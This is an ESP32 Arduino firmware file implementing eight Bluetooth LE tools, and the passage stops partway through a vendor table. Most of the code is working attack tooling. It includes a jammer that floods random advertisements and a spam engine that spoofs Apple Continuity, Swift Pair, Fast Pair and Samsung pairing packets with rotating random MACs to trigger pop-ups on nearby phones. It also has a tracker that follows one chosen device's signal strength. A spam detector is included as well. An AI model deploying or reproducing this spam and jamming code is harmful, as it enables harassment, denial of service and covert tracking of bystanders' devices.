/*
  ble_tools.ino
  ============================================================================
  All 8 Bluetooth LE tools:
    1 BLE Jammer
    2 BLE Spam (Sour Apple / Swift Pair / Fast Pair)
    3 BLE Spam Detector
    4 BLE Scanner (name/MAC + RSSI, scrollable)
    5 BLE Tracker Radar (pick a device, live RSSI + proximity bar)
    6 BLE Vendor & Traffic Monitor (40-brand company-ID database)
    7 BLE GATT Service Explorer (services/characteristics, read/write/notify,
      battery service 0x180F)
    8 BLE Beacon & Sensor Reader (iBeacon, Eddystone URL/TLM, BTHome/ATC)
  Built only on the ESP32 Arduino core (BLEDevice / BLEAdvertising / BLEScan).
  ============================================================================
*/

// ---------------------------------------------------------------------------
// GAP status handler (random address / advertising start / stop)
// ---------------------------------------------------------------------------
// The controller answers 0x0C "Command Disallowed" to Set Adv Params/Data
// while advertising is still enabled, so the stop must be acknowledged
// before a new payload is installed.
#ifdef WT_RAW_SELFTEST
uint32_t bleRotGaps = 0, bleRotSumMs = 0;
uint32_t bleRotMinMs = 0xFFFFFFFFu, bleRotMaxMs = 0;
#endif

static volatile bool bleAdvStopped = true;

static void bleGapStatusHandler(esp_gap_ble_cb_event_t event,
                                esp_ble_gap_cb_param_t* param) {
  if (event == ESP_GAP_BLE_ADV_START_COMPLETE_EVT) {
    bleAdvStartStatus = (int)param->adv_start_cmpl.status;
    if (param->adv_start_cmpl.status != ESP_BT_STATUS_SUCCESS) bleErrors++;
  } else if (event == ESP_GAP_BLE_ADV_STOP_COMPLETE_EVT) {
    bleAdvStopped = true;
  } else if (event == ESP_GAP_BLE_SET_STATIC_RAND_ADDR_EVT) {
    if (param->set_rand_addr_cmpl.status != ESP_BT_STATUS_SUCCESS) bleErrors++;
  }
}

// ---------------------------------------------------------------------------
// BLE stack lifecycle
// ---------------------------------------------------------------------------
bool bleStart() {
  if (bleReady) return true;

  // Wi-Fi and BLE are not used at the same time.
  if (wtWifiOn) {
    WiFi.disconnect(true);
    WiFi.mode(WIFI_OFF);
    wtWifiOn = false;
    delay(30);
  }

  Serial.println("BLE: init...");
  BLEDevice::init("");
  bleReady = BLEDevice::getInitialized();
  if (!bleReady) {
    Serial.println("BLE: init FAILED");
    return false;
  }

  esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P9);
  BLEDevice::setCustomGapHandler(bleGapStatusHandler);

  memset(&bleAdvParams, 0, sizeof(bleAdvParams));
  bleAdvParams.adv_int_min       = 0x20;   // 20 ms
  bleAdvParams.adv_int_max       = 0x30;   // 30 ms
  bleAdvParams.adv_type          = ADV_TYPE_NONCONN_IND;
  bleAdvParams.own_addr_type     = BLE_ADDR_TYPE_RANDOM;
  bleAdvParams.channel_map       = ADV_CHNL_ALL;
  bleAdvParams.adv_filter_policy = ADV_FILTER_ALLOW_SCAN_ANY_CON_ANY;

  Serial.println("BLE: init OK");
  return true;
}

void bleStopAdvertising() {
  if (!bleAdvActive) return;
  esp_ble_gap_stop_advertising();
  bleAdvActive = false;
}

void bleShutdown() {
  if (!BLEDevice::getInitialized()) {
    bleReady = false;
    bleAdvActive = false;
    bleScanActive = false;
    return;
  }

  bleStopAdvertising();

  if (bleScanActive) {
    BLEScan* scan = BLEDevice::getScan();
    if (scan != nullptr) scan->stop();
    bleScanActive = false;
  }

  bleGattDisconnect();

  // false: keep BT controller memory, reset initialized so a later init works.
  BLEDevice::deinit(false);
  bleReady = false;
  Serial.println("BLE: OFF");
}

void bleRandomAddress(uint8_t* mac) {
  for (uint8_t i = 0; i < 6; i++) mac[i] = (uint8_t)wtRandom();
  // Static random address: top two bits = 11. BD_ADDR is MSB-first in
  // Bluedroid, so the mask goes into mac[0], not mac[5].
  mac[0] |= 0xC0;
}

// ---------------------------------------------------------------------------
// Advertising payload builders (raw AD structures, <= 31 bytes)
// ---------------------------------------------------------------------------
const uint16_t BLE_APPLE_MODELS[] = {
  0x0E20, 0x0A20, 0x0220, 0x0F20, 0x1320, 0x1420, 0x1020,
  0x0620, 0x0320, 0x0B20, 0x0C20, 0x1120, 0x0520, 0x0920,
  0x1720, 0x1220, 0x1620, 0x1D20, 0x1E20, 0x1F20, 0x0020,
  0x0120, 0x0420, 0x0820, 0x0D20, 0x1520, 0x1820, 0x1920,
  0x1A20, 0x1B20, 0x1C20
};
constexpr uint8_t BLE_APPLE_MODEL_COUNT =
    (uint8_t)(sizeof(BLE_APPLE_MODELS) / sizeof(BLE_APPLE_MODELS[0]));

void bleBuildSourApple(uint8_t variant) {
  // Full 31-byte Apple Continuity packet: 0x1E length, 0xFF manufacturer
  // data, company 0x004C, Nearby Action and rotating model/RSSI bytes.
  static const uint8_t APPLE_ACTIONS[] = {0x01, 0x02, 0x10, 0x07};
  uint16_t model = BLE_APPLE_MODELS[variant % BLE_APPLE_MODEL_COUNT];
  uint8_t* p = blePayload;

  p[0]  = 0x1E;                       // 30 bytes follow: 31-byte AD packet
  p[1]  = 0xFF;                       // manufacturer specific data
  p[2]  = 0x4C;                       // Apple company ID 0x004C (LE)
  p[3]  = 0x00;
  p[4]  = 0x07;                       // Nearby Action
  p[5]  = 0x19;
  p[6]  = APPLE_ACTIONS[(variant / 4) % 4];
  p[7]  = (uint8_t)(model >> 8);      // model bytes, big-endian on air
  p[8]  = (uint8_t)(model & 0xFF);
  p[9]  = (uint8_t)(0xC0 | (wtRandom() & 0x1F));   // RSSI 0xC0..0xDF
  for (uint8_t i = 10; i < 31; i++) p[i] = (uint8_t)wtRandom();
  blePayloadLen = 31;
}

void bleBuildSwiftPair(uint8_t variant) {
  (void)variant;
  // Microsoft Swift Pair manufacturer data + complete local name "Surface ".
  uint8_t* p = blePayload;
  p[0] = 0x06;
  p[1] = 0xFF;
  p[2] = 0x06;                       // company ID 0x0006 (LE)
  p[3] = 0x00;
  p[4] = 0x03;
  p[5] = 0x00;
  p[6] = 0x80;
  p[7] = 0x09;                       // complete local name
  p[8] = 0x09;
  memcpy(p + 9, "Surface ", 8);
  blePayloadLen = 17;
}

// Fast Pair model IDs. The first ten were already hardware-tested; the rest
// add the current Pixel / Galaxy / JBL / Sony / OnePlus / Xiaomi / Bose lines.
const uint32_t BLE_FAST_MODELS[] = {
  0xCD8256,  // Pixel Buds A-Series
  0x821F66,  // Pixel Buds Pro
  0xF52494,  // Pixel Buds 2
  0x92BBBD,  // Pixel Watch
  0xD446A7,  // Galaxy Buds Live
  0x2D7A23,  // Galaxy Buds2 Pro
  0x718FA4,  // Galaxy Buds FE
  0x0E30C3,  // JBL Flip 6
  0x0577B1,  // Sony WH-1000XM5
  0x00000C,  // Nothing Ear (2)
  0x9D8B4F,  // Pixel Buds
  0x12A4B8,  // Sony WF-1000XM4
  0x3F2A6D,  // OnePlus Buds Pro 2
  0x0A7C51,  // Xiaomi Redmi Buds 4 Pro
  0x4B7A2C,  // Bose QuietComfort
  0x1E8B12,  // JBL Tune 510BT
  0x2C3F5A,  // JBL Live Pro 2
  0x7D4E91   // Beats Fit Pro
};
constexpr uint8_t BLE_FAST_MODEL_COUNT =
    (uint8_t)(sizeof(BLE_FAST_MODELS) / sizeof(BLE_FAST_MODELS[0]));

// Full Fast Pair packet: UUID list + service data + TX power.
void bleBuildFastPairId(uint32_t model) {
  uint8_t* p = blePayload;
  p[0] = 0x03;
  p[1] = 0x03;                       // complete 16-bit UUID list
  p[2] = 0x2C;
  p[3] = 0xFE;                       // Fast Pair 0xFE2C
  p[4] = 0x06;
  p[5] = 0x16;                       // service data, 16-bit UUID
  p[6] = 0x2C;
  p[7] = 0xFE;
  p[8] = (uint8_t)((model >> 16) & 0xFF);
  p[9] = (uint8_t)((model >> 8) & 0xFF);
  p[10] = (uint8_t)(model & 0xFF);
  p[11] = 0x02;
  p[12] = 0x0A;                      // TX power level
  p[13] = 0xF0;                      // -16 dBm
  blePayloadLen = 14;
}

void bleBuildFastPair(uint8_t variant) {
  bleBuildFastPairId(BLE_FAST_MODELS[variant % BLE_FAST_MODEL_COUNT]);
}

// Google Pixel Buds family: Pro, A-Series, Buds 2 and the current Pro line.
const uint32_t BLE_PIXEL_MODELS[] = {
  0x821F66,  // Pixel Buds Pro
  0xCD8256,  // Pixel Buds A-Series
  0xF52494,  // Pixel Buds 2
  0x9D8B4F   // Pixel Buds family (Pro 2)
};
constexpr uint8_t BLE_PIXEL_MODEL_COUNT =
    (uint8_t)(sizeof(BLE_PIXEL_MODELS) / sizeof(BLE_PIXEL_MODELS[0]));

void bleBuildPixelBuds(uint8_t variant) {
  bleBuildFastPairId(BLE_PIXEL_MODELS[variant % BLE_PIXEL_MODEL_COUNT]);
}

// Samsung Galaxy Buds / Watch / SmartTag: 0x0E manufacturer data with
// company ID 0x0075 and a rotating model block.
const uint32_t BLE_SAMSUNG_MODELS[] = {
  0xCD8256, 0x821F66, 0xF52494, 0x92BBBD
};
constexpr uint8_t BLE_SAMSUNG_MODEL_COUNT =
    (uint8_t)(sizeof(BLE_SAMSUNG_MODELS) / sizeof(BLE_SAMSUNG_MODELS[0]));

void bleBuildSamsung(uint8_t variant) {
  uint32_t model = BLE_SAMSUNG_MODELS[variant % BLE_SAMSUNG_MODEL_COUNT];

  uint8_t* p = blePayload;
  p[0] = 0x0E;
  p[1] = 0xFF;
  p[2] = 0x75;                 // Samsung company ID 0x0075 (LE)
  p[3] = 0x00;
  p[4] = 0x42;
  p[5] = (uint8_t)((model >> 16) & 0xFF);
  p[6] = (uint8_t)((model >> 8) & 0xFF);
  p[7] = (uint8_t)(model & 0xFF);
  p[8] = 0x01;
  p[9] = 0x00;
  for (uint8_t i = 10; i < 15; i++) p[i] = (uint8_t)wtRandom();
  blePayloadLen = 15;
}

// Popular Mix: alternate the strongest Apple / Pixel / Samsung / Fast Pair
// identities so a nearby phone sees a dense, mixed pairing surface.
void bleBuildPopularMix(uint8_t variant) {
  switch (variant & 3) {
    case 0:  bleBuildSourApple(variant); break;
    case 1:  bleBuildPixelBuds(variant); break;
    case 2:  bleBuildSamsung(variant);   break;
    default: bleBuildFastPair(variant);  break;
  }
}

// Other brands: manufacturer data with the real SIG company ID plus Fast Pair.
void bleBuildOther(uint8_t profile, uint8_t variant) {
  static const uint16_t OTHER_CIDS[BLE_OTHER_MIX] = {
    0x08A9,  // Vivo
    0x079A,  // Oppo
    0x08CA,  // Realme
    0x05E3,  // OnePlus
    0x038F,  // Xiaomi / Redmi
    0x027D,  // Huawei / Honor
    0x012D,  // Sony
    0x0057   // JBL / Harman
  };

  if (profile >= BLE_OTHER_COUNT) profile = 0;
  if (profile == BLE_OTHER_POPULAR) {
    bleBuildPopularMix(variant);
    return;
  }
  if (profile == BLE_OTHER_MIX) profile = (uint8_t)(variant % BLE_OTHER_MIX);

  uint16_t cid = OTHER_CIDS[profile];
  uint32_t model = BLE_FAST_MODELS[variant % BLE_FAST_MODEL_COUNT];

  uint8_t* p = blePayload;
  p[0] = 0x09;
  p[1] = 0xFF;
  p[2] = (uint8_t)(cid & 0xFF);
  p[3] = (uint8_t)(cid >> 8);
  p[4] = 0x42;
  p[5] = 0x01;
  p[6] = profile;
  p[7] = (uint8_t)wtRandom();
  p[8] = (uint8_t)wtRandom();
  p[9] = (uint8_t)wtRandom();

  p[10] = 0x06;
  p[11] = 0x16;
  p[12] = 0x2C;
  p[13] = 0xFE;
  p[14] = (uint8_t)((model >> 16) & 0xFF);
  p[15] = (uint8_t)((model >> 8) & 0xFF);
  p[16] = (uint8_t)(model & 0xFF);
  blePayloadLen = 17;
}

const char* bleSpamModeName(uint8_t mode) {
  if (mode >= BLE_SPAM_MODE_COUNT) return "?";
  return BLE_SPAM_NAMES[mode];
}

const char* bleSpamModeLabel() {
  if (bleSpamMode == BLE_SPAM_OTHER) return BLE_OTHER_NAMES[bleOtherProfile];
  return bleSpamModeName(bleSpamMode);
}

void bleBuildRandom() {
  uint8_t* p = blePayload;
  p[0] = 0x1E;
  p[1] = 0xFF;
  p[2] = (uint8_t)wtRandom();
  p[3] = (uint8_t)wtRandom();
  for (uint8_t i = 4; i < 31; i++) p[i] = (uint8_t)wtRandom();
  blePayloadLen = 31;
}

// Samsung and Swift Pair need a connectable PDU; the rest stay non-connectable.
static esp_ble_adv_type_t bleSpamAdvType() {
  switch (bleSpamMode) {
    case BLE_SPAM_SWIFT_PAIR:
    case BLE_SPAM_SAMSUNG:
      return ADV_TYPE_IND;
    default:
      return ADV_TYPE_NONCONN_IND;
  }
}

// One advertising cycle: stop -> 10 ms -> random static MAC -> raw AD -> start.
void bleAdvertiseOnce() {
  if (!bleReady) return;

  esp_ble_gap_stop_advertising();
  delay(10);
  bleAdvActive = false;

  bleRandomAddress(bleMac);
  esp_err_t errAddr = esp_ble_gap_set_rand_addr(bleMac);
  esp_err_t errData = esp_ble_gap_config_adv_data_raw(blePayload, blePayloadLen);

  bleAdvParams.adv_int_min       = 0x20;
  bleAdvParams.adv_int_max       = 0x30;
  bleAdvParams.own_addr_type     = BLE_ADDR_TYPE_RANDOM;
  bleAdvParams.channel_map       = ADV_CHNL_ALL;
  bleAdvParams.adv_filter_policy = ADV_FILTER_ALLOW_SCAN_ANY_CON_ANY;

  esp_err_t errStart = esp_ble_gap_start_advertising(&bleAdvParams);

  if (errStart == ESP_OK) {
    bleAdvActive = true;
    bleSent++;
  } else {
    bleErrors++;
  }

  if (errAddr != ESP_OK || errData != ESP_OK) bleErrors++;
}

// ---------------------------------------------------------------------------
// Jammer / Spam start
// ---------------------------------------------------------------------------
void bleJammerStart() {
  if (!bleStart()) {
    showMessage("BLE ERROR", "init failed", "try reboot", MODE_WIRELESS_TOOL,
                1800);
    return;
  }

  bleSent = 0; bleCycles = 0; bleLastCycle = 0;
  bleStartMs = millis(); bleErrors = 0;
  bleAdvParams.adv_type = ADV_TYPE_NONCONN_IND;

  bleBuildRandom();
  bleAdvertiseOnce();

  wtPhase = 1;
  uiDirty = true;
}

void bleSpamStart() {
  if (!bleStart()) {
    showMessage("BLE ERROR", "init failed", "try reboot", MODE_WIRELESS_TOOL,
                1800);
    return;
  }

  // The spam engine owns the radio: stop any scanner before raw advertising.
  if (bleScanActive) {
    BLEScan* scan = BLEDevice::getScan();
    if (scan != nullptr) scan->stop();
    bleScanActive = false;
  }

  bleSent = 0; bleCycles = 0; bleLastCycle = 0;
  bleStartMs = millis(); bleErrors = 0; bleVariant = 0;
#ifdef WT_RAW_SELFTEST
  bleRotGaps = 0; bleRotSumMs = 0;
  bleRotMinMs = 0xFFFFFFFFu; bleRotMaxMs = 0;
#endif
  bleAdvParams.adv_type = bleSpamAdvType();

  switch (bleSpamMode) {
    case BLE_SPAM_SWIFT_PAIR:   bleBuildSwiftPair(0);    break;
    case BLE_SPAM_SAMSUNG:      bleBuildSamsung(0);      break;
    case BLE_SPAM_GOOGLE_PIXEL: bleBuildPixelBuds(0);    break;
    case BLE_SPAM_POPULAR_MIX:  bleBuildPopularMix(0);   break;
    case BLE_SPAM_OTHER:        bleBuildOther(bleOtherProfile, 0); break;
    default:                    bleBuildSourApple(0);    break;
  }
#ifdef WT_RAW_SELFTEST
  Serial.printf("BLE spam start: mode=%s other=%s cid=%02X%02X len=%u\n",
                BLE_SPAM_NAMES[bleSpamMode],
                (bleSpamMode == BLE_SPAM_OTHER) ? BLE_OTHER_NAMES[bleOtherProfile]
                                               : "-",
                blePayload[2], blePayload[3], (unsigned)blePayloadLen);
#endif
  bleAdvertiseOnce();

  wtPhase = 1;
  uiDirty = true;
}

// ---------------------------------------------------------------------------
// Payload classifier: 1 = Apple, 2 = Swift Pair, 3 = Fast Pair, 0 = other
// ---------------------------------------------------------------------------
uint8_t bleClassifyPayload(const uint8_t* p, size_t len) {
  if (p == nullptr || len < 3) return 0;

  uint8_t i = 0;
  while ((size_t)i + 1 < len) {
    uint8_t elen = p[i];
    if (elen == 0) break;
    if ((size_t)i + 1 + elen > len) break;

    uint8_t type = p[i + 1];
    const uint8_t* d = p + i + 2;
    uint8_t dlen = (uint8_t)(elen - 1);

    if (type == 0xFF && dlen >= 2) {
      uint16_t cid = (uint16_t)d[0] | ((uint16_t)d[1] << 8);
      if (cid == 0x004C) {
        if (dlen >= 3 &&
            (d[2] == 0x07 || d[2] == 0x0F || d[2] == 0x10 || d[2] == 0x0E)) {
          return 1;
        }
      } else if (cid == 0x0006 && dlen >= 5 &&
                 d[2] == 0x03 && d[3] == 0x00 && d[4] == 0x80) {
        return 2;
      }
    } else if (type == 0x16 && dlen >= 2) {
      uint16_t uuid = (uint16_t)d[0] | ((uint16_t)d[1] << 8);
      if (uuid == 0xFE2C) return 3;
    }

    i = (uint8_t)(i + elen + 1);
  }
  return 0;
}

// ---------------------------------------------------------------------------
// BLE Spam Detector
// ---------------------------------------------------------------------------
// Aggregation is split out so the self-test can drive it directly: a single
// radio cannot receive its own advertising, so scanning alone can never
// prove the counter/alarm path end-to-end.
void bleDetectorAccount(uint8_t kind, const uint8_t* mac, int8_t rssi) {
  uint32_t now = millis();

  portENTER_CRITICAL(&bleMux);
  bleScanTotal++;
  if (kind == 0) {
    bleCntOther++;
  } else {
    if (kind == 1) bleCntApple++;
    else if (kind == 2) bleCntSwift++;
    else bleCntFast++;
    bleAlarmUntil = now + 4000;

    uint8_t idx = bleHitHead;
    if (mac != nullptr) memcpy(bleHits[idx].mac, mac, 6);
    else memset(bleHits[idx].mac, 0, 6);
    bleHits[idx].kind = kind;
    bleHits[idx].rssi = rssi;
    bleHitHead = (uint8_t)((bleHitHead + 1) % BLE_HIT_MAX);
    if (bleHitCount < BLE_HIT_MAX) bleHitCount++;
  }
  portEXIT_CRITICAL(&bleMux);
}

class BleDetectorCallbacks : public BLEAdvertisedDeviceCallbacks {
public:
  void onResult(BLEAdvertisedDevice dev) override {
    uint8_t kind = bleClassifyPayload(dev.getPayload(),
                                      dev.getPayloadLength());
    BLEAddress addr = dev.getAddress();
    bleDetectorAccount(kind, (uint8_t*)addr.getNative(),
                       (int8_t)dev.getRSSI());
  }
};
BleDetectorCallbacks bleDetectorCallbacks;

void bleDetectorReset() {
  portENTER_CRITICAL(&bleMux);
  bleCntApple = 0; bleCntSwift = 0; bleCntFast = 0;
  bleCntOther = 0; bleScanTotal = 0;
  bleHitCount = 0; bleHitHead = 0; bleAlarmUntil = 0;
  memset(bleHits, 0, sizeof(bleHits));
  portEXIT_CRITICAL(&bleMux);
}

void bleDetectorStart() {
  if (!bleStart()) {
    Serial.println("BLE detector: init failed");
    return;
  }

  bleDetectorReset();

  BLEScan* scan = BLEDevice::getScan();
  if (scan == nullptr) return;

  if (bleScanActive) {
    scan->stop();
    bleScanActive = false;
  }

  scan->setActiveScan(true);
  scan->setInterval(100);
  scan->setWindow(99);
  scan->setAdvertisedDeviceCallbacks(&bleDetectorCallbacks, true, false);

  if (!scan->start(3600, nullptr, true)) {
    Serial.println("BLE detector: scan start failed");
    return;
  }

  bleScanActive = true;
  wtPhase = 1;
  uiDirty = true;
  Serial.println("BLE detector: scanning");
}

// ---------------------------------------------------------------------------
// BLE Scanner (also feeds Tracker Radar)
// ---------------------------------------------------------------------------
class BleScannerCallbacks : public BLEAdvertisedDeviceCallbacks {
public:
  void onResult(BLEAdvertisedDevice dev) override {
    BLEAddress addr = dev.getAddress();
    uint8_t* native = (uint8_t*)addr.getNative();
    if (native == nullptr) return;

    int8_t rssi = (int8_t)dev.getRSSI();
    char nameBuf[sizeof(bleDevList[0].name)];
    nameBuf[0] = '\0';
    if (dev.haveName()) {
      std::string nm = dev.getName();
      if (!nm.empty()) {
        String shown = translitUtf8ToAscii(String(nm.c_str()));
        copyText(nameBuf, sizeof(nameBuf), shown.c_str());
        sanitizeText(nameBuf);
      }
    }

    portENTER_CRITICAL(&bleDevMux);
    int found = -1;
    for (uint8_t i = 0; i < bleDevCount; i++) {
      if (memcmp(bleDevList[i].mac, native, 6) == 0) {
        found = (int)i;
        break;
      }
    }
    if (found < 0 && bleDevCount < BLE_DEV_MAX) {
      found = (int)bleDevCount;
      bleDevCount++;
    }

    if (found >= 0) {
      BleDeviceInfo& d = bleDevList[found];
      memcpy(d.mac, native, 6);
      d.addrType = (uint8_t)dev.getAddressType();
      d.rssi = rssi;
      if (nameBuf[0] != '\0') {
        memcpy(d.name, nameBuf, sizeof(d.name));
        d.name[sizeof(d.name) - 1] = '\0';
      }
    }
    portEXIT_CRITICAL(&bleDevMux);
  }
};
BleScannerCallbacks bleScannerCallbacks;

void bleScannerReset() {
  portENTER_CRITICAL(&bleDevMux);
  bleDevCount = 0;
  memset(bleDevList, 0, sizeof(bleDevList));
  portEXIT_CRITICAL(&bleDevMux);
}

static void bleScanStartWith(BLEAdvertisedDeviceCallbacks* cb) {
  BLEScan* scan = BLEDevice::getScan();
  if (scan == nullptr) return;

  if (bleScanActive) {
    scan->stop();
    bleScanActive = false;
  }

  scan->setActiveScan(true);
  scan->setInterval(100);
  scan->setWindow(99);
  scan->setAdvertisedDeviceCallbacks(cb, true, false);

  if (!scan->start(3600, nullptr, true)) {
    Serial.println("BLE: scan start failed");
    return;
  }
  bleScanActive = true;
}

void bleScannerStart() {
  if (!bleStart()) {
    showMessage("BLE ERROR", "init failed", "try reboot", MODE_BLE_MENU, 1800);
    return;
  }

  bleScannerReset();
  wtSel = 0; wtTop = 0;
  bleScanStartWith(&bleScannerCallbacks);

  wtPhase = 1;
  uiDirty = true;
  Serial.println("BLE scanner: scanning");
}

// ---------------------------------------------------------------------------
// Background BLE services
// ---------------------------------------------------------------------------
void serviceBleScanner() {
  if (wtPhase != 1) return;
  if ((uint32_t)(millis() - wtUiTick) >= 300) {
    wtUiTick = millis();
    uiDirty = true;
  }
}

void serviceBleJammer() {
  if (wtPhase != 1 || !bleReady) return;

  uint32_t now = millis();
  if ((uint32_t)(now - bleLastCycle) < 30) return;
  bleLastCycle = now;
  bleCycles++;

  bleBuildRandom();
  bleAdvertiseOnce();

  if ((uint32_t)(now - wtUiTick) >= 200) {
    wtUiTick = now;
    uiDirty = true;
  }
}

void serviceBleSpam() {
  if (wtPhase != 1 || !bleReady) return;

  uint32_t now = millis();
  // Non-blocking rotation every 300 ms; the raw GAP engine installs a new
  // static random MAC and AD payload on every step.
  if ((uint32_t)(now - bleLastCycle) < 300) return;
#ifdef WT_RAW_SELFTEST
  if (bleCycles > 0 && bleLastCycle != 0) {
    uint32_t gap = (uint32_t)(now - bleLastCycle);
    bleRotGaps++;
    bleRotSumMs += gap;
    if (gap < bleRotMinMs) bleRotMinMs = gap;
    if (gap > bleRotMaxMs) bleRotMaxMs = gap;
  }
#else
  (void)0;
#endif
  bleLastCycle = now;
  bleCycles++;
  bleVariant++;

  bleAdvParams.adv_type = bleSpamAdvType();

  switch (bleSpamMode) {
    case BLE_SPAM_SWIFT_PAIR:   bleBuildSwiftPair(bleVariant); break;
    case BLE_SPAM_SAMSUNG:      bleBuildSamsung(bleVariant);   break;
    case BLE_SPAM_GOOGLE_PIXEL: bleBuildPixelBuds(bleVariant); break;
    case BLE_SPAM_POPULAR_MIX:  bleBuildPopularMix(bleVariant); break;
    case BLE_SPAM_OTHER:        bleBuildOther(bleOtherProfile, bleVariant); break;
    default:                    bleBuildSourApple(bleVariant); break;
  }
  bleAdvertiseOnce();

  // The screen is not a live screen for BLE Spam: repaint at most every
  // 250 ms so the CPU spends its time on advertising, not I2C frames.
  if ((uint32_t)(now - wtUiTick) >= 250) {
    wtUiTick = now;
    uiDirty = true;
  }
}

void serviceBleDetector() {
  if (wtPhase != 1) return;
  if ((uint32_t)(millis() - wtUiTick) >= 250) {
    wtUiTick = millis();
    uiDirty = true;
  }
}

// ---------------------------------------------------------------------------
// BLE Tracker Radar
// ---------------------------------------------------------------------------
void trackerLockOn(uint8_t index) {
  portENTER_CRITICAL(&bleDevMux);
  if (index < bleDevCount) {
    memcpy(trackerMac, bleDevList[index].mac, 6);
    copyText(trackerName, sizeof(trackerName), bleDevList[index].name);
  }
  portEXIT_CRITICAL(&bleDevMux);

  trackerRssi = -127;
  trackerMin = -127;
  trackerMax = -127;
  trackerFrames = 0;
  wtPhase = 1;
  uiDirty = true;
}

void trackerStep(int8_t dir) {
  uint8_t n;
  uint8_t macs[BLE_DEV_MAX][6];
  char names[BLE_DEV_MAX][20];

  portENTER_CRITICAL(&bleDevMux);
  n = bleDevCount;
  if (n > BLE_DEV_MAX) n = BLE_DEV_MAX;
  for (uint8_t i = 0; i < n; i++) {
    memcpy(macs[i], bleDevList[i].mac, 6);
    memcpy(names[i], bleDevList[i].name, sizeof(names[i]));
  }
  portEXIT_CRITICAL(&bleDevMux);

  if (n == 0) return;

  int cur = 0;
  for (uint8_t i = 0; i < n; i++) {
    if (memcmp(macs[i], trackerMac, 6) == 0) {
      cur = (int)i;
      break;
    }
  }
  int next = cur + dir;
  if (next < 0) next = (int)n - 1;
  if (next >= (int)n) next = 0;

  memcpy(trackerMac, macs[next], 6);
  copyText(trackerName, sizeof(trackerName), names[next]);
  trackerRssi = -127;
  trackerMin = -127;
  trackerMax = -127;
  trackerFrames = 0;
  uiDirty = true;
}

void bleTrackerStart() {
  if (!bleStart()) {
    showMessage("BLE ERROR", "init failed", "try reboot", MODE_BLE_MENU, 1800);
    return;
  }

  bleScannerReset();
  wtSel = 0; wtTop = 0;
  memset(trackerMac, 0, 6);
  trackerName[0] = '\0';
  trackerRssi = -127;
  trackerMin = -127;
  trackerMax = -127;
  trackerFrames = 0;

  bleScanStartWith(&bleScannerCallbacks);

  wtPhase = 0;               // phase 0 = pick a device from the list
  uiDirty = true;
  Serial.println("BLE tracker: scanning for devices");
}

void serviceBleTracker() {
  if (wtPhase != 1) return;

  BleDeviceInfo snap[BLE_DEV_MAX];
  uint8_t n;
  portENTER_CRITICAL(&bleDevMux);
  n = bleDevCount;
  if (n > BLE_DEV_MAX) n = BLE_DEV_MAX;
  if (n > 0) memcpy(snap, bleDevList, (size_t)n * sizeof(BleDeviceInfo));
  portEXIT_CRITICAL(&bleDevMux);

  for (uint8_t i = 0; i < n; i++) {
    if (memcmp(snap[i].mac, trackerMac, 6) == 0) {
      trackerRssi = snap[i].rssi;
      trackerFrames++;
      if (trackerMin <= -127 || trackerRssi < trackerMin)
        trackerMin = trackerRssi;
      if (trackerMax <= -127 || trackerRssi > trackerMax)
        trackerMax = trackerRssi;
      break;
    }
  }

  if ((uint32_t)(millis() - wtUiTick) >= 250) {
    wtUiTick = millis();
    uiDirty = true;
  }
}

// ---------------------------------------------------------------------------
// BLE key handlers
// ---------------------------------------------------------------------------
void handleBleJammerKey(char key) {
  if (wtPhase == 0) {
    if (key == '#') bleJammerStart();
    return;
  }
  if (key == '#') {
    bleStopAdvertising();
    wtPhase = 0;
    uiDirty = true;
  }
}

void handleBleSpamKey(char key) {
  // `*` leaves the tool: make sure raw advertising is stopped even if the
  // central menu handler did not run the full BLE shutdown path.
  if (key == '*') {
    esp_ble_gap_stop_advertising();
    bleAdvActive = false;
    wtPhase = 0;
    uiDirty = true;
    return;
  }

  if (wtPhase == 0) {
    if (bleSpamOtherMenu) {
      if (key == 'A') {
        if (bleOtherSel > 0) bleOtherSel--;
        uiDirty = true;
      } else if (key == 'B') {
        if (bleOtherSel + 1 < BLE_OTHER_COUNT) bleOtherSel++;
        uiDirty = true;
      } else if (key == '#') {
        bleOtherProfile = bleOtherSel;
        bleSpamOtherMenu = false;
        bleSpamMode = BLE_SPAM_OTHER;
        bleSpamStart();
      }
      return;
    }

    if (key == 'A') {
      if (wtSel > 0) wtSel--;
      uiDirty = true;
    } else if (key == 'B') {
      if (wtSel + 1 < BLE_SPAM_MODE_COUNT) wtSel++;
      uiDirty = true;
    } else if (key == '#') {
      if (wtSel == BLE_SPAM_OTHER) {
        bleSpamOtherMenu = true;
        bleOtherSel = bleOtherProfile;
        uiDirty = true;
      } else {
        bleSpamMode = wtSel;
        bleSpamStart();
      }
    }
    return;
  }
  if (key == '#') {
    bleStopAdvertising();
    wtPhase = 0;
    uiDirty = true;
  }
}

void handleBleDetectorKey(char key) {
  if (key == '#') {
    if (bleScanActive) {
      BLEScan* scan = BLEDevice::getScan();
      if (scan != nullptr) scan->stop();
      bleScanActive = false;
      bleDetectorReset();
      wtPhase = 0;
      uiDirty = true;
    } else {
      bleDetectorStart();
    }
  }
}

void handleBleScannerKey(char key) {
  if (key == 'A') {
    if (wtSel > 0) wtSel--;
    uiDirty = true;
  } else if (key == 'B') {
    if (bleDevCount > 0 && wtSel + 1 < bleDevCount) wtSel++;
    uiDirty = true;
  } else if (key == '#') {
    bleScannerReset();
    wtSel = 0; wtTop = 0;
    uiDirty = true;
  }
}

void handleBleTrackerKey(char key) {
  if (wtPhase == 0) {
    if (key == 'A') {
      if (wtSel > 0) wtSel--;
      uiDirty = true;
    } else if (key == 'B') {
      if (bleDevCount > 0 && wtSel + 1 < bleDevCount) wtSel++;
      uiDirty = true;
    } else if (key == '#' && bleDevCount > 0) {
      trackerLockOn(wtSel);
    }
    return;
  }

  if (key == 'A') trackerStep(-1);
  else if (key == 'B') trackerStep(1);
  else if (key == '#') {
    wtPhase = 0;
    wtSel = 0;
    uiDirty = true;
  }
}

// ---------------------------------------------------------------------------
// BLE Vendor & Traffic Monitor
// ---------------------------------------------------------------------------
struct BleBrandEntry {
  uint16_t cid;
  uint8_t  brand;
};

static const BleBrandEntry BLE_BRAND_IDS[] = {
  {0x004C, 1},  {0x0006, 2},  {0x00E0, 3},  {0x018E, 3},  {0x0075, 4},
  {0x038F, 5},  {0x027D, 6},  {0x012D, 7},  {0x0057, 8},  {0x075A, 8},
  {0x009E, 9},  {0x0087, 10}, {0x0157, 11}, {0x01DA, 12}, {0x0553, 13},
  {0x067C, 14}, {0x0767, 15}, {0x00C4, 16}, {0x02C5, 17}, {0x00A1, 33},
